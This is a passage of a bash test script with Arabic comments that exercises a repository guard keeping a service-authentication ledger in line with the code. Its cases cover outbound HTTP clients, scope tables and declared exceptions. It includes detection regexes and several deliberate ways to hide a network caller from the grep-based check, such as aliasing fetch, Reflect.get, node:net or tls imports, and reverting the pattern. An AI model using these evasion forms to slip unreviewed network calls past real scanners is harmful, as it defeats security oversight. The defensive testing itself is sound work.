printf 'export class HttpBillingPort {}\n' > "$S_NEW/services/dispatch/src/infrastructure/http-billing.ts"
t "عميلٌ صادرٌ جديدٌ بلا صفٍّ في السجلِّ يُسقِط" fail _sac "$S_NEW"

# ونفسُ العميلِ إن أُعلِنَ مؤجَّلاً بمرجعِه يمرّ: الحارسُ يطلب إعلاناً لا كمالاً
S_NEWDECL="$(_sac_root newdeclared)"
printf 'export class HttpBillingPort {}\n' > "$S_NEWDECL/services/dispatch/src/infrastructure/http-billing.ts"
sed -i 's|<!-- coverage-ledger:end -->|\| `services/dispatch/src/infrastructure/http-billing.ts` \| billing \| مؤجَّل \| بوّابةُ M1-04 \|\n<!-- coverage-ledger:end -->|' \
  "$S_NEWDECL/docs/07-security/SERVICE_AUTH_ENFORCEMENT.md"
t "العميلُ الجديدُ المُعلَنُ مؤجَّلاً بمرجعٍ يمرّ (إعلانٌ لا كمال)" pass _sac "$S_NEWDECL"

# البابُ 3: سجلٌّ يدَّعي توقيعاً لا وجودَ له
S_LIE="$(_sac_root lyingledger)"
printf 'export class HttpMatchingPort {}\n' > "$S_LIE/services/dispatch/src/infrastructure/http-matching.ts"
t "سجلٌّ يقول «موقَّع» ولا signRequest في الشفرةِ يُسقِط" fail _sac "$S_LIE"

# والعكسُ خطرٌ أيضاً: شفرةٌ توقِّعُ وسجلٌّ متأخِّرٌ يقول «مؤجَّل»
S_STALE="$(_sac_root staleledger)"
printf 'export class HttpGeographyPort { constructor(o) { this.signRequest = o.signRequest; } }\n' \
  > "$S_STALE/services/matching/src/infrastructure/http-geography.ts"
t "شفرةٌ توقِّعُ وسجلٌّ يقول «مؤجَّل» يُسقِط (سجلٌّ متأخِّرٌ)" fail _sac "$S_STALE"

# البابُ 4: دَينٌ بلا مرجعِ بوّابةٍ
S_NOREF="$(_sac_root noref)"
sed -i 's|بوّابةُ M1-04|بلا مرجعٍ|' "$S_NOREF/docs/07-security/SERVICE_AUTH_ENFORCEMENT.md"
t "صفٌّ «مؤجَّل» بلا مرجعِ M1-04 يُسقِط" fail _sac "$S_NOREF"

# البابُ 5: حدٌّ مُعلَنٌ مفروضاً ولا إنفاذَ في شفرتِه
S_NOENF="$(_sac_root noenforce)"
printf 'const app = fastify();\n' > "$S_NOENF/services/matching/src/http/app.ts"
t "حدٌّ مُعلَنٌ مفروضاً بلا registerServiceIdentity يُسقِط" fail _sac "$S_NOENF"

# البابُ 1: السجلُّ نفسُه
S_NOLED="$(_sac_root noledger)"; rm -f "$S_NOLED/docs/07-security/SERVICE_AUTH_ENFORCEMENT.md"
t "غيابُ سجلِّ التغطيةِ يُسقِط" fail _sac "$S_NOLED"

S_NOMARK="$(_sac_root nomarker)"
sed -i 's|<!-- coverage-ledger:start -->||' "$S_NOMARK/docs/07-security/SERVICE_AUTH_ENFORCEMENT.md"
t "سجلٌّ بلا علامةِ بدايةٍ يُسقِط" fail _sac "$S_NOMARK"

# ولا حدَّ مُعلَنٌ أصلاً: دفعةٌ تدّعي إنفاذاً ولا تسمّي حدَّها
S_NOSVC="$(_sac_root nosvc)"
sed -i 's|^enforced: matching$||' "$S_NOSVC/docs/07-security/SERVICE_AUTH_ENFORCEMENT.md"
t "سجلٌّ بلا حدٍّ مُعلَنٍ مفروضاً يُسقِط" fail _sac "$S_NOSVC"

# ── البابُ 6: جدولُ الصلاحيّاتِ يُطابِقُ الشفرةَ (23/N) ──────────────────────
# الجذرُ الصناعيُّ أعلاه لا ثابتَ صلاحيّاتٍ فيه، فيُبنى جذرٌ ثانٍ يضيفُ إلى الحدِّ
# ملفَّ هويّةٍ بثابتٍ مُصدَّرٍ وكتلةً مُعلَّمةً صادقةً — ثمَّ تُطفَّرُ الحالاتُ.
# وكلُّ حالةٍ تُثبِتُ باباً بذاتِه: الناقصُ · المُختلَقُ · العلامةُ المحذوفةُ.
_sac_scope_root() { # _sac_scope_root <tag>
  local R; R="$(_sac_root "scope_$1")"
  cat > "$R/services/matching/src/http/service-identity.ts" <<'TS'
export const MATCHING_SCOPES = {
  a: "matching:candidates:evaluate",
  b: "matching:candidacy:read",
} as const;
TS
  cat >> "$R/docs/07-security/SERVICE_AUTH_ENFORCEMENT.md" <<'MD'

<!-- matching-scopes:begin -->

| الصلاحيّة | المسار |
|---|---|
| `matching:candidates:evaluate` | `POST /matching/candidates` |
| `matching:candidacy:read` | `GET /candidacy/{driver}` |

<!-- matching-scopes:end -->
MD
  printf '%s\n' "$R"
}

S_SC_OK="$(_sac_scope_root ok)"
t "جدولُ صلاحيّاتٍ مُعلَّمٌ مُطابِقٌ للشفرةِ يمرّ" pass _sac "$S_SC_OK"

# صلاحيّةٌ أُضيفت إلى الشفرةِ ولم تُكتَبْ — العيبُ الذي أُنشئَ البابُ 6 له
S_SC_MISS="$(_sac_scope_root missing)"
sed -i 's|  b: "matching:candidacy:read",|  b: "matching:candidacy:read",\n  c: "matching:rulesets:read",|' \
  "$S_SC_MISS/services/matching/src/http/service-identity.ts"
t "صلاحيّةٌ مفروضةٌ في الشفرةِ وغيرُ مكتوبةٍ تُسقِط" fail _sac "$S_SC_MISS"

# والعكسُ خطرٌ أيضاً: جدولٌ يُعلِنُ صلاحيّةً لا تفرضُها الشفرةُ
S_SC_INV="$(_sac_scope_root invented)"
sed -i 's|<!-- matching-scopes:end -->|\| `matching:decisions:read` \| `GET /matching/decisions/{id}` \|\n\n<!-- matching-scopes:end -->|' \
  "$S_SC_INV/docs/07-security/SERVICE_AUTH_ENFORCEMENT.md"
t "صلاحيّةٌ مكتوبةٌ لا تفرضُها الشفرةُ تُسقِط" fail _sac "$S_SC_INV"

# وحذفُ العلامةِ لا يُسكِتُ الحارسَ: الغيابُ إخفاقٌ لا مرورٌ
S_SC_NOMARK="$(_sac_scope_root nomark)"
sed -i 's|<!-- matching-scopes:begin -->||' \
  "$S_SC_NOMARK/docs/07-security/SERVICE_AUTH_ENFORCEMENT.md"
t "حذفُ علامةِ الكتلةِ يُسقِط (لا تُشترى الخُضرةُ بحذفِ الحارسِ)" fail _sac "$S_SC_NOMARK"

# وحدٌّ بلا ثابتِ صلاحيّاتٍ لا يُطلَبُ منه جدولٌ: الحارسُ لا يخترعُ شرطاً —
# الجذرُ هنا فيه ملفُّ هويّةٍ بلا ثابتٍ مُصدَّرٍ، فيمرُّ البابُ 6 بلا جدولٍ.
S_SC_NONE="$(_sac_root scope_none)"
t "حدٌّ بلا ثابتِ صلاحيّاتٍ مُصدَّرٍ لا يُطلَبُ منه جدولٌ" pass _sac "$S_SC_NONE"

# وحدٌّ مُعلَنٌ مفروضاً وملفُّ هويّتِه منقولٌ عن موضعِه يُسقِط: نقلُ الملفِّ
# كانَ سيُخرِسُ البابَ 6 بلا هذا الشرطِ — فالإخراسُ نفسُه صارَ إخفاقاً.
S_SC_MOVED="$(_sac_scope_root moved)"
mv "$S_SC_MOVED/services/matching/src/http/service-identity.ts" \
   "$S_SC_MOVED/services/matching/src/http/identity.ts"
t "ملفُّ هويّةٍ منقولٌ عن موضعِه المُعلَنِ يُسقِط" fail _sac "$S_SC_MOVED"

# ── البابُ 7: لا مُناديَ خامٍ خارجَ البصرِ (24/N · إقفالُ RISK-0027) ──────────
S_FE_OK="$(_sac_root fe_ok)"
t "جذرٌ كلُّ مُنادِيهِ عملاءُ مُحصَونَ يمرّ" pass _sac "$S_FE_OK"

# مُنادٍ خامٌ بأيِّ اسمٍ لا يتبعُ تسميةَ العملاءِ: كانَ يمرُّ بلا حسابٍ قبلَ البابِ 7
S_FE_HIDDEN="$(_sac_root fe_hidden)"
printf 'export async function ping() { return fetch("http://x/orders"); }\n' \
  > "$S_FE_HIDDEN/services/matching/src/infrastructure/sneaky-caller.ts"
t "مُنادٍ خامٌ بلا ذكرٍ ولا استثناءٍ يُسقِط" fail _sac "$S_FE_HIDDEN"

# وإعلانُهُ استثناءً بسببِهِ يُمرِّرُهُ — الحارسُ يطلبُ إعلاناً لا صمتاً
S_FE_DECL="$(_sac_root fe_decl)"
printf 'export async function ping() { return fetch("http://x/orders"); }\n' \
  > "$S_FE_DECL/services/matching/src/infrastructure/sneaky-caller.ts"
sed -i 's|<!-- fetch-exceptions:end -->|\| `services/matching/src/infrastructure/sneaky-caller.ts` \| مِعْوانٌ صناعيٌّ \|\n\n<!-- fetch-exceptions:end -->|' \
  "$S_FE_DECL/docs/07-security/SERVICE_AUTH_ENFORCEMENT.md"
t "مُنادٍ خامٌ مُعلَنٌ استثناءً بسببِهِ يمرّ" pass _sac "$S_FE_DECL"

# والاستثناءُ الميتُ يُسقِط: سطرٌ لملفٍّ غيرِ موجودٍ يُخفي انحرافاً كما يُخفيهِ الصمتُ
S_FE_DEAD="$(_sac_root fe_dead)"
sed -i 's|<!-- fetch-exceptions:end -->|\| `services/matching/src/infrastructure/gone.ts` \| ملفٌّ محذوفٌ \|\n\n<!-- fetch-exceptions:end -->|' \
  "$S_FE_DEAD/docs/07-security/SERVICE_AUTH_ENFORCEMENT.md"
t "استثناءٌ لملفٍّ غيرِ موجودٍ (ميتٌ) يُسقِط" fail _sac "$S_FE_DEAD"

# ولا يُدَسُّ عميلٌ حقيقيٌّ في الاستثناءاتِ ليُعفى من السّجلِّ
S_FE_CLIENT="$(_sac_root fe_client)"
sed -i 's|<!-- fetch-exceptions:end -->|\| `services/dispatch/src/infrastructure/http-matching.ts` \| محاولةُ إعفاءٍ \|\n\n<!-- fetch-exceptions:end -->|' \
  "$S_FE_CLIENT/docs/07-security/SERVICE_AUTH_ENFORCEMENT.md"
t "عميلٌ صادرٌ مُدرَجٌ في الاستثناءاتِ يُسقِط" fail _sac "$S_FE_CLIENT"

# وحذفُ كتلةِ الاستثناءاتِ لا يُسكِتُ البابَ
S_FE_NOBLOCK="$(_sac_root fe_noblock)"
sed -i 's|<!-- fetch-exceptions:begin -->||' \
  "$S_FE_NOBLOCK/docs/07-security/SERVICE_AUTH_ENFORCEMENT.md"
t "حذفُ كتلةِ الاستثناءاتِ يُسقِط" fail _sac "$S_FE_NOBLOCK"

# وأهمُّها: عميلُ bots/ صارَ مرئيّاً — وهذا عينُ RISK-0027
S_FE_BOT="$(_sac_root fe_bot)"
mkdir -p "$S_FE_BOT/bots/customer-bot/src/infrastructure"
printf 'export class P { async go() { return fetch("http://x/negotiations"); } }\n' \
  > "$S_FE_BOT/bots/customer-bot/src/infrastructure/http-negotiations.ts"
t "عميلُ bots/ غيرُ مذكورٍ في السّجلِّ يُسقِط (البصرُ الموسَّعُ)" fail _sac "$S_FE_BOT"

# ── البابُ 7 (G-S9.19 · CLM-0654): الجالبُ المحقونُ صارَ مرئيّاً ─────────────
# عمى البابِ 7 الأصليُّ لم يكن في `fetch(` الخامِ بل فيمن خزّنَهُ باسمٍ آخرَ: هذا
# هوَ شكلُ الهروبِ التاريخيِّ (عميلُ catalog-read-port.ts القديمُ في search كانَ
# يُنادي marketplace بلا هويّةٍ وبـ`this.fetchImpl(` فلم يُرَ — RISK-0027/G-S9.19).
# الجذرُ الصناعيُّ هنا **بلا `fetch(` خامِ إطلاقاً**: إن مرَّ الحارسُ القديمُ فعيبُهُ.
S_FE_INJ="$(_sac_root fe_inj)"
printf 'export class CatalogReadPort {\n  constructor(private readonly fetchImpl: (input: RequestInfo) => Promise<Response>) {}\n  async list() { return this.fetchImpl("http://x/marketplace/products"); }\n}\n' \
  > "$S_FE_INJ/services/matching/src/infrastructure/catalog-read-port.ts"
t "جالبٌ محقونٌ بلا raw fetch( ولا ذكرٍ ولا استثناءٍ يُسقِط (G-S9.19)" fail _sac "$S_FE_INJ"

# وإعلانُهُ استثناءً بسببِهِ يُمرّرُهُ: الحارسُ يطلبُ إعلاناً صادقاً لا صمتاً
S_FE_INJ_DECL="$(_sac_root fe_inj_decl)"
printf 'export class CatalogReadPort {\n  constructor(private readonly fetchImpl: typeof globalThis.fetch) {}\n  async list() { return this.fetchImpl("http://x/marketplace/products"); }\n}\n' \
  > "$S_FE_INJ_DECL/services/matching/src/infrastructure/catalog-read-port.ts"
sed -i 's|<!-- fetch-exceptions:end -->|\| `services/matching/src/infrastructure/catalog-read-port.ts` \| جالبٌ صناعيٌّ محقونٌ مُعلَنٌ \|\n\n<!-- fetch-exceptions:end -->|' \
  "$S_FE_INJ_DECL/docs/07-security/SERVICE_AUTH_ENFORCEMENT.md"
t "جالبٌ محقونٌ مُعلَنٌ استثناءً بسببِهِ يمرّ (G-S9.19)" pass _sac "$S_FE_INJ_DECL"

# ومرجعُ globalThis.fetch المخزّنُ باسمٍ آخرَ مرئيٌّ هوَ الآخرُ: جذرُ تركيبٍ
# يمرّرُ الجالبَ إلى عميلٍ موقّعٍ لا يُحصى بنفسِهِ إن لم يُعلَن
S_FE_GTF="$(_sac_root fe_gtf)"
mkdir -p "$S_FE_GTF/packages/tick-scheduler/src"
printf 'const transport = globalThis.fetch;\nexport const call = () => transport("http://x/ticks");\n' \
  > "$S_FE_GTF/packages/tick-scheduler/src/main.ts"
t "مرجعُ globalThis.fetch مخزَّنٌ باسمٍ آخرَ بلا ذكرٍ ولا استثناءٍ يُسقِط (G-S9.19)" fail _sac "$S_FE_GTF"

# والتخزينُ باسمٍ آخرَ عبر الإسنادِ (`= fetch`) مرئيٌّ هوَ الآخرُ: هذا الشكلُ أفلتَ
# منَ النمطِ الأصليِّ تماماً (لا `fetch(` ولا `globalThis`) — قُيِّسَ بعدَ مراجعةٍ
# مستقّلةٍ لأولِ مرةٍ (CLM-0654): الإشارةُ في موضعِ القيمةِ تُحصى كالنداءِ.
S_FE_ALIAS="$(_sac_root fe_alias)"
printf 'const send = fetch;\nexport const call = () => send("http://x/marketplace/products");\n' \
  > "$S_FE_ALIAS/services/matching/src/infrastructure/catalog-read-port.ts"
t "تخزينُ fetch باسمٍ آخرَ (= fetch) بلا ذكرٍ ولا استثناءٍ يُسقِط (G-S9.19 · بعدَ المراجعةِ)" fail _sac "$S_FE_ALIAS"

# الطفرةُ الحاكمةُ: إعادةُ الحارسِ إلى نمطِهِ القديمِ (raw fetch( وحدَهُ) تُعيد
# العَمى فتُمرّرُ الهروبَ التاريخيَّ نفسَهُ — برهانٌ بأنّ إسقاطَ الحالةِ أعلاهُ
# سببُهُ النمطُ الموسّعُ لا شيءٌ آخرَ، وأنّ بلا بصرٍ جديدٍ لا إخفاقَ (تحكيمٌ سلبيٌّ).
S_FE_INJ_BLIND="$(_sac_root fe_inj_blind)"
printf 'export class CatalogReadPort {\n  constructor(private readonly fetchImpl: typeof globalThis.fetch) {}\n  async list() { return this.fetchImpl("http://x/marketplace/products"); }\n}\n' \
  > "$S_FE_INJ_BLIND/services/matching/src/infrastructure/catalog-read-port.ts"
python3 -c 'import sys,pathlib; p=pathlib.Path(sys.argv[1])/"scripts/checks/validate-service-auth-coverage.sh"; s=p.read_text(); i=s.index("RAW_PATTERN="); j=s.index(chr(10),i); p.write_text(s[:i]+"RAW_PATTERN=\x27\\bfetch\\(\x27"+s[j:])' "$S_FE_INJ_BLIND"
t "النمطُ القديمُ (raw fetch( وحدَهُ) يُمرّرُ الهروبَ المحقونَ نفسَهُ — العَمى المُعادُ يُقاسُ" pass _sac "$S_FE_INJ_BLIND"

# حدٌّ مُعلَنٌ مُقاسٌ لا مخفيٌّ (CLM-0654 · 2026-10-21): الحارسُ grep لا AST، فلا
# يستثني التعليقات. ملفٌّ لا يذكرُ fetch إلا في تعليقٍ — بلا أيِّ نداءٍ حقيقيٍّ —
# **يُحصى** ويُسقِطُ ما لم يُعلَن (إيجابيّةٌ كاذبةٌ مقصودةٌ: الخطأُ نحوَ البصرِ لا
# العمى). هذهِ الحالةُ تُثبّتُ السلوكَ الفعليَّ كي لا يَدّعيَ وصفٌ عكسَهُ.
S_FE_CMT="$(_sac_root fe_comment_only)"
printf '// TODO: replace with fetch("http://x/marketplace/products") once signed\nexport const noop = () => undefined;\n' \
  > "$S_FE_CMT/services/matching/src/infrastructure/catalog-read-port.ts"
t "ذكرُ fetch( في تعليقٍ وحدَهُ يُحصى ويُسقِط بلا استثناءٍ (حدٌّ مُعلَن: لا AST)" fail _sac "$S_FE_CMT"
# ── البابُ 7 (G-S9.19 · CLM-0667): عملاءُ HTTP غيرُ المباشرينَ ──────────────────
# قيسَ 2026-10-23 على نمطِ CLM-0654: خمسةُ أشكالٍ تُنادي حدّاً داخليّاً ولا يراها
# البابُ 7 — وحداتُ Node المدمجةُ (لا تمرُّ بـpackage.json فلا يقفلُها البابُ 8)،
# والتفكيكُ بإعادةِ التسميةِ، والوصولُ بالأقواسِ، وReflect.get. كلُّ جذرٍ هنا بلا
# `fetch(` ولا `= fetch` ولا `globalThis.fetch`: إن مرَّ الحارسُ فعيبُهُ.
_sac_g7() { # _sac_g7 <tag> <content> → جذرٌ فيهِ catalog-read-port.ts بالمحتوى
  local R; R="$(_sac_root "$1")"
  printf '%b' "$2" > "$R/services/matching/src/infrastructure/catalog-read-port.ts"
  printf '%s' "$R"
}
S_G7_HTTP="$(_sac_g7 g7_node_http 'import { request } from "node:http";\nexport const call = () => request("http://wasla-marketplace:3000/products");\n')"
t "وحدةُ node:http المدمجةُ بلا ذكرٍ ولا استثناءٍ تُسقِط (G-S9.19 · CLM-0667)" fail _sac "$S_G7_HTTP"
S_G7_HTTPS="$(_sac_g7 g7_https_require 'const https = require("https");\nexport const call = () => https.get("https://x/marketplace/products");\n')"
t "require(\"https\") بلا ذكرٍ ولا استثناءٍ يُسقِط (G-S9.19 · CLM-0667)" fail _sac "$S_G7_HTTPS"
S_G7_H2="$(_sac_g7 g7_http2_dynamic 'export const call = async () => (await import("node:http2")).connect("http://x");\n')"
t "استيرادُ node:http2 الديناميكيُّ بلا ذكرٍ ولا استثناءٍ يُسقِط (G-S9.19 · CLM-0667)" fail _sac "$S_G7_H2"
S_G7_DESTR="$(_sac_g7 g7_destructure 'const { fetch: send } = globalThis;\nexport const call = () => send("http://x/marketplace/products");\n')"
t "التفكيكُ بإعادةِ التسميةِ ({ fetch: send } = globalThis) يُسقِط (G-S9.19 · CLM-0667)" fail _sac "$S_G7_DESTR"
S_G7_BRACKET="$(_sac_g7 g7_bracket 'const send = globalThis["fetch"];\nexport const call = () => send("http://x/marketplace/products");\n')"
t "الوصولُ بالأقواسِ (globalThis[\"fetch\"]) يُسقِط (G-S9.19 · CLM-0667)" fail _sac "$S_G7_BRACKET"
S_G7_REFLECT="$(_sac_g7 g7_reflect 'const send = Reflect.get(globalThis, "fetch");\nexport const call = () => send("http://x/marketplace/products");\n')"
t "Reflect.get(globalThis, \"fetch\") يُسقِط (G-S9.19 · CLM-0667)" fail _sac "$S_G7_REFLECT"

# سالبةٌ: الخادمُ الواردُ (createServer) يُحصى لأنّ النمطَ يرى الاستيرادَ لا الاتجاهَ،
# فيمرُّ بإعلانٍ صادقٍ بسببِهِ — الحارسُ يطلبُ إعلاناً لا صمتاً.
S_G7_SRV="$(_sac_g7 g7_server_declared 'import { createServer } from "node:http";\nexport const srv = createServer((_q, r) => r.end("ok"));\n')"
sed -i 's|<!-- fetch-exceptions:end -->|\| `services/matching/src/infrastructure/catalog-read-port.ts` \| خادمٌ واردٌ صناعيٌّ (createServer) بلا نداءٍ صادرٍ \|\n\n<!-- fetch-exceptions:end -->|' \
  "$S_G7_SRV/docs/07-security/SERVICE_AUTH_ENFORCEMENT.md"
# الإعلانُ كُتِبَ فعلاً — وإلا مرَّت السالبةُ فارغةً (كما مرَّت في المرحلةِ الحمراءِ
# لأنّ النمطَ القديمَ لم يرَ الملفَّ أصلاً): لا سالبةَ تمرُّ لسببٍ غيرِ سببِها.
t "إعلانُ الخادمِ الواردِ مكتوبٌ في كتلةِ الاستثناءاتِ (حارسُ الحالةِ السالبةِ · CLM-0667)" pass \
  grep -qF '| `services/matching/src/infrastructure/catalog-read-port.ts` | خادمٌ واردٌ صناعيٌّ' "$S_G7_SRV/docs/07-security/SERVICE_AUTH_ENFORCEMENT.md"
# والخادمُ نفسُهُ بلا إعلانٍ يُسقِطُ: الاستثناءُ هوَ سببُ المرورِ لا شيءٌ آخرُ
S_G7_SRV_UNDECL="$(_sac_g7 g7_server_undeclared 'import { createServer } from "node:http";\nexport const srv = createServer((_q, r) => r.end("ok"));\n')"
t "خادمُ node:http الواردُ بلا إعلانٍ يُسقِط — الإعلانُ هوَ سببُ المرورِ (CLM-0667)" fail _sac "$S_G7_SRV_UNDECL"
t "خادمُ node:http الواردُ المُعلَنُ استثناءً بسببِهِ يمرّ (G-S9.19 · CLM-0667)" pass _sac "$S_G7_SRV"
# سالبةٌ: كلمةُ fetch في نصٍّ أو اسمٍ لا يُنادي (مثلُ `prefetch:` أو `"fetched"`)
# لا تُحصى — الأشكالُ الجديدةُ مُقيَّدةٌ بموضعِ القيمةِ لا بأيِّ ذكرٍ.
S_G7_WORDS="$(_sac_g7 g7_words 'export const opts = { prefetch: true, label: "fetched" };\nexport const f = (o: { fetchedAt: string }) => o.fetchedAt;\n')"
t "كلماتٌ تحوي fetch بلا إشارةِ قيمةٍ (prefetch: · \"fetched\") لا تُحصى فتمرّ (G-S9.19 · CLM-0667)" pass _sac "$S_G7_WORDS"

# الطفرةُ الحاكمةُ: إعادةُ النمطِ إلى صيغةِ CLM-0654 تُعيدُ العمى فتمرُّ الأشكالُ
# الخمسةُ — برهانٌ بأنّ إسقاطَها أعلاهُ سببُهُ التوسعةُ وحدَها (تحكيمٌ سلبيٌّ).
_sac_g7_revert() { # يُعيدُ RAW_PATTERN إلى صيغةِ CLM-0654 حرفيّاً
  python3 -c 'import sys,pathlib; p=pathlib.Path(sys.argv[1])/"scripts/checks/validate-service-auth-coverage.sh"; s=p.read_text(); i=s.index("RAW_PATTERN="); j=s.index(chr(10),i); old=sys.argv[2]; p.write_text(s[:i]+"RAW_PATTERN="+chr(39)+old+chr(39)+s[j:])' "$1" '\bfetch\s*\(|\bfetch[A-Z][A-Za-z0-9_]*\s*\(|\b[a-z]+Fetch[A-Za-z0-9_]*\s*\(|\bglobalThis\.fetch\b|=\s*fetch\b|\btypeof\s+fetch\b|\(\s*fetch\s*[,)]|,\s*fetch\s*[,)]|\.fetch\b'
}
for tag in node_http https_require http2_dynamic destructure bracket reflect; do
  case $tag in
    node_http) c='import { request } from "node:http";\nexport const call = () => request("http://x/products");\n' ;;
    https_require) c='const https = require("https");\nexport const call = () => https.get("https://x/products");\n' ;;
    http2_dynamic) c='export const call = async () => (await import("node:http2")).connect("http://x");\n' ;;
    destructure) c='const { fetch: send } = globalThis;\nexport const call = () => send("http://x/products");\n' ;;
    bracket) c='const send = globalThis["fetch"];\nexport const call = () => send("http://x/products");\n' ;;
    reflect) c='const send = Reflect.get(globalThis, "fetch");\nexport const call = () => send("http://x/products");\n' ;;
  esac
  S_G7_BLIND="$(_sac_g7 "g7_blind_$tag" "$c")"
  _sac_g7_revert "$S_G7_BLIND"
  t "نمطُ CLM-0654 يُمرّرُ الشكلَ $tag — العمى المُعادُ يُقاسُ (CLM-0667)" pass _sac "$S_G7_BLIND"
done

# ── البابُ 7-د (G-S9.19 · CLM-0681): المقابسُ الخامّ ────────────────────────
# فجوةُ المقابسِ الخامّ المُعلَنةُ في بصرِ البابِ 7: `node:net`/`node:tls`/`node:dgram` — لا
# تمرُّ عبرَ package.json فلا يقفلُها البابُ 8، ولا تشبهُ fetch فيعمى عنها البابُ 7.
# القياسُ على الشجرةِ الحيّةِ: كلُّ مراجعِها استيرادٌ نوعيٌّ (`import type {
# AddressInfo }` في عشرِ ملفّاتِ e2e) لا استخدامٌ تشغيليٌّ — فالحارسُ الجديدُ لا
# يُحصي النوعيَّ (يُمحى ترجمةً) ويُسقِطُ التشغيليَّ. الحالاتُ الثلاثُ السالبةُ
# الأولى تشغيليّةٌ صريحةٌ في ملفِّ عميلٍ بلا ذكرٍ ولا استثناءٍ: إن مرَّت فوُجدَ العمى.
S_G7SOCKET_NET="$(_sac_g7 g7s_net_runtime 'import { connect } from "node:net";\nexport const dial = () => connect(3000, "wasla-marketplace");\n')"
t "استيرادُ node:net التشغيليُّ بلا ذكرٍ ولا استثناءٍ يُسقِط (G-S9.19 · CLM-0681)" fail _sac "$S_G7SOCKET_NET"
S_G7SOCKET_TLS="$(_sac_g7 g7s_tls_require 'const tls = require("tls");\nexport const dial = () => tls.connect(443, "wasla-marketplace");\n')"
t "require(\"tls\") بلا بادئةٍ وبلا ذكرٍ ولا استثناءٍ يُسقِط (G-S9.19 · CLM-0681)" fail _sac "$S_G7SOCKET_TLS"
S_G7SOCKET_DGRAM="$(_sac_g7 g7s_dgram_dynamic 'export const dial = async () => (await import("node:dgram")).createSocket("udp4");\n')"
t "استيرادُ node:dgram الديناميكيُّ بلا ذكرٍ ولا استثناءٍ يُسقِط (G-S9.19 · CLM-0681)" fail _sac "$S_G7SOCKET_DGRAM"
# سالبةٌ موجبةُ التحكّمِ: الاستيرادُ النوعيُّ المُمحى ترجمةً لا يُحصى — وهي حالةُ
# الشجرةِ الحيّةِ نفسُها (عشرُ ملفّاتِ e2e تستوردُ AddressInfo نوعيًّا وحدَها)، فلو
# حُصيَ لصارَ الاستثناءُ قاعدةً تُخفي الفرقَ بينَ النوعيِّ والتشغيليِّ.
S_G7SOCKET_TYPEONLY="$(_sac_g7 g7s_net_typeonly 'import type { AddressInfo } from "node:net";\nexport const port = (a: AddressInfo) => a.port;\n')"
t "الاستيرادُ النوعيُّ (\`import type { AddressInfo }\`) لا يُحصى فيمرّ (G-S9.19 · CLM-0681)" pass _sac "$S_G7SOCKET_TYPEONLY"
# الطفرةُ الحاكمةُ: حذفُ بابِ 7-د من نسخةِ الحارسِ داخلَ الجذرِ يُعيدُ العمى
# فتمرُّ الأشكالُ الثلاثةُ — برهانٌ بأنّ إسقاطَها سببُهُ البابُ وحدَهُ (تحكيمٌ سلبيٌّ).
_sac_g7_sockets_revert() { # يحذفُ بابَ 7-د (بينَ العلامتَينِ) من نسخةِ الحارسِ داخلَ الجذرِ
  python3 -c 'import sys,pathlib; p=pathlib.Path(sys.argv[1])/"scripts/checks/validate-service-auth-coverage.sh"; s=p.read_text(); i=s.index("begin-raw-sockets"); j=s.index("end-raw-sockets"); k=s.index(chr(10), j); p.write_text(s[:i]+"# raw-sockets-section-removed"+s[k:])' "$1"
}
for tag in net_runtime tls_require dgram_dynamic; do
  case $tag in
    net_runtime) c='import { connect } from "node:net";\nexport const dial = () => connect(3000, "wasla-marketplace");\n' ;;
    tls_require) c='const tls = require("tls");\nexport const dial = () => tls.connect(443, "wasla-marketplace");\n' ;;
    dgram_dynamic) c='export const dial = async () => (await import("node:dgram")).createSocket("udp4");\n' ;;
  esac
  S_G7SOCKET_BLIND="$(_sac_g7 "g7s_blind_$tag" "$c")"
  _sac_g7_sockets_revert "$S_G7SOCKET_BLIND"
  t "حذفُ بابِ 7-د يُمرّرُ المقبسَ $tag — العمى المُعادُ يُقاسُ (CLM-0681)" pass _sac "$S_G7SOCKET_BLIND"
done

# ── البابُ 7-د (G-S9.19 · CLM-0682): الاستثناءُ النوعيُّ تعليمةً لا سطراً ──────
# مراجعةٌ مستقلةٌ كشفت عيبَ CLM-0681: استثناءُ `import type` كانَ يُطبَّقُ على
# السطرِ كلماتٍ (ورودِ العبارةِ) لا على التعليمةِ — فسطرٌ تشغيليٌّ يحملُ التعليقَ
# `// import type` أو `require` في السطرِ نفسِهِ بعدَ استيرادٍ نوعيٍّ كانَ يُستثنى خطأً.
# الإصلاحُ: قصُّ تعليمةِ الاستيرادِ النوعيِّ من رأسِ السطرِ ثمّ فحصُ الباقي.
S_G7SOCKET2_CMT="$(_sac_g7 g7s2_runtime_comment 'import { connect } from "node:net"; // import type\nexport const dial = () => connect(3000, "wasla-marketplace");\n')"
t "تعليقُ \`// import type\` على سطرٍ تشغيليٍّ لا يُستثنى — الثغرةُ مُقفَلةٌ (CLM-0682)" fail _sac "$S_G7SOCKET2_CMT"
S_G7SOCKET2_SAMEROW="$(_sac_g7 g7s2_type_then_require 'import type { AddressInfo } from "node:net"; const tls = require("tls");\nexport const dial = (a: AddressInfo) => tls.connect(a.port, "wasla-marketplace");\n')"
t "require(\"tls\") في السطرِ نفسِهِ بعدَ استيرادٍ نوعيٍّ لا يُستثنى (CLM-0682)" fail _sac "$S_G7SOCKET2_SAMEROW"
# تحكّمٌ موجبٌ: الاستيرادُ النوعيُّ متعدّدُ الأسطرِ (ذيلُ `} from "net";` في سطرٍ
# بلا تعليمةٍ) لا يُحصى — القصُّ يعرفُ ذيلَ الاستيرادِ النوعيِّ لا يقطعُ غيرَهُ.
S_G7SOCKET2_MULTILINE="$(_sac_g7 g7s2_typeonly_multiline 'import type {\n  AddressInfo,\n} from "node:net";\nexport const port = (a: AddressInfo) => a.port;\n')"
t "الاستيرادُ النوعيُّ متعدّدُ الأسطرِ لا يُحصى فيمرّ (CLM-0682)" pass _sac "$S_G7SOCKET2_MULTILINE"
# الطفرةُ الحاكمةُ: إعادةُ الاستثناءِ إلى منطقِ CLM-0681 (ورودِ العبارةِ في السطرِ)
# تُعيدُ الثغرةَ فتمرُّ الحالتانِ — برهانٌ بأنّ إسقاطَهُما سببُهُ الإصلاحُ وحدَهُ.
_sac_g7_sockets2_revert() { # يُعيدُ منطقَ CLM-0681 (ورودِ العبارةِ) في نسخةِ الحارسِ داخلَ الجذرِ
  python3 -c 'import sys,pathlib; p=pathlib.Path(sys.argv[1])/"scripts/checks/validate-service-auth-coverage.sh"; s=p.read_text(); i=s.index("s/^[[:space:]]*(import"); j=s.index("//''", i); p.write_text(s[:i]+"s/.*import type.*//"+s[j+2:])' "$1"
}
for tag in runtime_comment type_then_require; do
  case $tag in
    runtime_comment) c='import { connect } from "node:net"; // import type\nexport const dial = () => connect(3000, "wasla-marketplace");\n' ;;
